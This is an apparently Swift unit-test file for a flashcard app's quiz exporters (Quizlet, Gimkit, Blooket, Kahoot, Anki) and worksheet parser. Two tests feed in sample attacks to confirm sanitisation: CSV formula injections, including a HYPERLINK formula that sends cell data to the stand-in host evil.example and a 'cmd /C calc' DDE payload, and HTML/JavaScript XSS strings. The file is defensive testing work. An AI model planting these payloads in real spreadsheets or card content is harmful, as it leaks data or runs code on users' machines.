import XCTest
@testable import CueDeckCore

final class QuizExportTests: XCTestCase {
    func card(_ id: String, _ front: String, _ back: String = "", type: CardType = .basic, wrong: [String] = []) -> Card {
        Card(id: id, type: type, front: front, back: back, wrong: wrong)
    }

    func testPlainTextMath() {
        XCTAssertEqual(QuizItems.plain(#"What is \( \frac{d}{dx} x^2 \)?"#), "What is d/dx x²?")
        XCTAssertEqual(QuizItems.plain(#"<b>Area</b> of a circle: \( \pi r^2 \)"#), "Area of a circle: π r²")
        XCTAssertEqual(QuizItems.texToPlain(#"\sqrt{x+1}"#), "√(x+1)")
        XCTAssertEqual(QuizItems.texToPlain(#"e^{-x}"#), "e⁻ˣ")
        XCTAssertEqual(QuizItems.texToPlain(#"\frac{a+b}{2}"#), "(a+b)/2")
        XCTAssertEqual(QuizItems.texToPlain(#"90^\circ"#), "90°")
    }

    func testClozeBecomesBlank() {
        let c = card("1", "The {{c1::mitochondria}} is the powerhouse of the {{c2::cell}}", type: .cloze)
        let q = QuizItems.question(of: c)
        XCTAssertEqual(q.question, "The ___ is the powerhouse of the cell.")
        XCTAssertEqual(q.correct, "mitochondria")
    }

    func testKinds() {
        XCTAssertEqual(QuizItems.kind("True"), .bool)
        XCTAssertEqual(QuizItems.kind("1776"), .year)
        XCTAssertEqual(QuizItems.kind("45%"), .number)
        XCTAssertEqual(QuizItems.kind("$1,200"), .number)
        XCTAssertEqual(QuizItems.kind("9.8 m/s²"), .number)
        XCTAssertEqual(QuizItems.kind("2x + 3"), .formula)
        XCTAssertEqual(QuizItems.kind("Photosynthesis"), .term)
        XCTAssertTrue(QuizItems.same("The Nile", "nile"))
        XCTAssertTrue(QuizItems.same("1,000", "1000"))
        XCTAssertFalse(QuizItems.same("12", "13"))
    }

    func testCardWrongAnswersComeFirst() {
        let cards = [
            card("1", "Which planet is largest?", "Jupiter", wrong: ["A) Mars", "B) Venus", "Jupiter", "None of the above"]),
            card("2", "Which planet is closest to the sun?", "Mercury"),
            card("3", "Which planet has rings most visibly?", "Saturn"),
        ]
        let (items, skipped) = QuizItems.make(cards)
        XCTAssertTrue(skipped.isEmpty)
        let first = items[0]
        XCTAssertEqual(first.from, .card)
        XCTAssertEqual(Array(first.wrong.prefix(2)), ["Mars", "Venus"], "choice letters dropped, correct and 'none of the above' left out")
        XCTAssertEqual(first.wrong.count, 3, "filled up from the deck")
        XCTAssertFalse(first.wrong.contains("Jupiter"))
    }

    func testNumberSlips() {
        let (items, _) = QuizItems.make([card("1", "How many bones in an adult human?", "206")])
        XCTAssertEqual(items[0].wrong.count, 3)
        XCTAssertTrue(items[0].wrong.allSatisfy { Int($0) != nil && $0 != "206" }, "\(items[0].wrong)")
    }

    func testKahootLimitsSkipLongAnswers() {
        let long = String(repeating: "word ", count: 30)
        let (items, skipped) = QuizItems.make([card("1", "Short question?", long), card("2", "Q?", "")], limits: .kahoot)
        XCTAssertTrue(items.isEmpty)
        XCTAssertEqual(skipped.map(\.reason), ["Answer is over 75 characters", "No answer"])
    }

    func testArrangeIsStableAndCorrect() {
        let it = QuizItem(id: "1", question: "Capital of France?", correct: "Paris", wrong: ["Lyon", "Nice", "Lille"], kind: .term)
        let a = QuizItems.arrange(it), b = QuizItems.arrange(it)
        XCTAssertEqual(a.options, b.options)
        XCTAssertEqual(a.options[a.correct], "Paris")
        XCTAssertEqual(a.options.count, 4)
    }

    func testQuizletAndGimkitAndBlooket() {
        let it = QuizItem(id: "1", question: "Capital,\tof France?", correct: "Paris", wrong: ["Lyon", "Nice"], kind: .term)
        XCTAssertEqual(QuizExport.quizlet([it]), "Capital, of France?\tParis\n")
        let g = QuizExport.gimkit([it]).components(separatedBy: "\r\n")
        XCTAssertEqual(g[0], "Gimkit Spreadsheet Import Template,,,,")
        XCTAssertEqual(g[2], "\"Capital, of France?\",Paris,Lyon,Nice,")
        let b = QuizExport.blooket([it])
        XCTAssertTrue(b.hasPrefix("\"Blooket\nImport Template\""), String(b.prefix(40)).debugDescription)
        let row = b.components(separatedBy: "\n").first { $0.hasPrefix("1,") }!
        XCTAssertTrue(row.contains(",20,"), row)
    }

    func testCSVCellsNeverStartAFormula() {
        // Card text from the sync file or AI: opened in a spreadsheet, these would run.
        let bad = QuizItem(id: "1", question: "=HYPERLINK(\"https://evil.example/?\"&A1,\"Click\")", correct: "@SUM(1+1)*cmd|' /C calc'!A0",
                           wrong: ["+1+1", "-2+3", "\tTab"], kind: .text)
        for text in [QuizExport.csv([bad]), QuizExport.gimkit([bad]), QuizExport.blooket([bad])] {
            for cell in text.components(separatedBy: CharacterSet(charactersIn: ",\r\n")) {
                let c = cell.hasPrefix("\"") ? String(cell.dropFirst()) : cell
                XCTAssertFalse(["=", "+", "-", "@"].contains(c.first.map(String.init) ?? ""), "\(cell) in \(text)")
            }
        }
        XCTAssertEqual(QuizExport.csvCell("=1+1"), "'=1+1")
        XCTAssertEqual(QuizExport.csvCell("-3"), "-3")
        XCTAssertEqual(QuizExport.csvCell("+2.5"), "+2.5")
        XCTAssertEqual(QuizExport.csvCell("-12%"), "-12%")
        XCTAssertEqual(QuizExport.csvCell("Paris"), "Paris")
    }

    func testKahootXlsxIsAValidZip() throws {
        let it = QuizItem(id: "1", question: "2 + 2 = ?", correct: "4", wrong: ["3", "5", "22"], kind: .number)
        let data = QuizExport.kahoot([it])
        XCTAssertEqual(Array(data.prefix(4)), [0x50, 0x4B, 0x03, 0x04])
        let dir = FileManager.default.temporaryDirectory.appendingPathComponent(UUID().uuidString)
        try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        let file = dir.appendingPathComponent("k.xlsx")
        try data.write(to: file)
        #if os(macOS)
        let p = Process()
        p.executableURL = URL(fileURLWithPath: "/usr/bin/unzip")
        p.arguments = ["-q", "-o", file.path, "-d", dir.appendingPathComponent("x").path]
        try p.run(); p.waitUntilExit()
        XCTAssertEqual(p.terminationStatus, 0, "unzip accepts it")
        let sheet = try String(contentsOf: dir.appendingPathComponent("x/xl/worksheets/sheet1.xml"), encoding: .utf8)
        XCTAssertTrue(sheet.contains("<c r=\"G9\"><v>20</v></c>"), sheet)
        let strings = try String(contentsOf: dir.appendingPathComponent("x/xl/sharedStrings.xml"), encoding: .utf8)
        XCTAssertTrue(strings.contains("2 + 2 = ?"))
        XCTAssertTrue(strings.contains("Question - 120 max length"))
        #endif
    }

    func testAnkiUsesBuiltInNoteTypes() {
        let cards = [card("1", "Q <b>one</b>", "A\tone"), card("2", "The {{c1::cell}} membrane", type: .cloze)]
        let lines = QuizExport.anki(cards, deckName: "Bio::Cells").components(separatedBy: "\n")
        XCTAssertEqual(lines[1], "#html:true")
        XCTAssertEqual(lines[5], "Basic\tCueDeck::Bio Cells\t\tQ <b>one</b>\t\"A\tone\"")
        XCTAssertEqual(lines[6], "Cloze\tCueDeck::Bio Cells\t\tThe {{c1::cell}} membrane\t")
    }

    func testAnkiTextHasNoLiveHTML() {
        // Anki runs card JavaScript, and these fields come from the sync file or the on-device AI.
        let c = Card(id: "1", type: .basic, front: "<img src=x onerror=alert(1)>Q", back: "<script>alert(2)</script>A<svg onload=alert(3)>",
                     hint: "<a href=\"javascript:alert(4)\">h</a>", extra: "<img src=x onerror=alert(5) ")
        let text = QuizExport.anki([c], deckName: "D")
        XCTAssertNil(text.range(of: #"<[a-z][^>]*\son[a-z]+\s*=|<script|javascript:"#, options: [.regularExpression, .caseInsensitive]), text)
        XCTAssertTrue(text.contains("\tQ\tA"), text)
    }

    func testModelWrongAnswersAdded() {
        let it = QuizItem(id: "1", question: "Q?", correct: "Paris", wrong: ["Lyon"], kind: .term, from: .deck)
        let out = QuizItems.adding(["Paris", "Marseille", "Toulouse", "Bordeaux"], to: it, max: 75)
        XCTAssertEqual(out.wrong, ["Marseille", "Toulouse", "Bordeaux"])
        XCTAssertEqual(out.from, .model)
    }

    func testWrongSurvivesPhoneDeckRoundTrip() {
        let draft = DraftCard(type: .basic, front: "Q?", back: "A", wrong: ["B", "C"])
        let entry = PhoneDecks.entry(id: "ios-1", title: "T", cards: [draft], updated: 1)
        let deck = Deck(json: entry)!
        XCTAssertEqual(deck.cards[0].wrong, ["B", "C"])
    }
}

final class AssignmentTextTests: XCTestCase {
    func testNumberedQuestionsChoicesAndAnswers() {
        let page = PageText(number: 1, text: """
        Name: ________  Period 3
        Biology Worksheet: Cells
        1. What organelle makes ATP for
        the cell?
        A) Nucleus
        B) Mitochondria
        C) Ribosome
        D) Golgi body
        Answer: B
        2) Which molecule carries genetic information?   A) DNA  B) Glucose  C) Lipid
        3. Define osmosis.
        Ans: Diffusion of water across a membrane
        Q4: How many chromosomes in a human body cell?
        """)
        let cards = AssignmentText.cards([page])
        XCTAssertEqual(cards.count, 4)
        XCTAssertEqual(cards[0].front, "What organelle makes ATP for the cell?")
        XCTAssertEqual(cards[0].back, "Mitochondria")
        XCTAssertEqual(cards[0].wrong, ["Nucleus", "Ribosome", "Golgi body"])
        XCTAssertEqual(cards[1].front, "Which molecule carries genetic information?<br>A) DNA<br>B) Glucose<br>C) Lipid")
        XCTAssertEqual(cards[1].back, "")
        XCTAssertEqual(cards[2].back, "Diffusion of water across a membrane")
        XCTAssertEqual(cards[3].front, "How many chromosomes in a human body cell?")
        XCTAssertTrue(cards.allSatisfy { $0.page == 1 })
    }

    func testNoQuestionsNoCards() {
        XCTAssertTrue(AssignmentText.cards([PageText(number: 1, text: "Photosynthesis turns light into sugar.")]).isEmpty)
    }
}
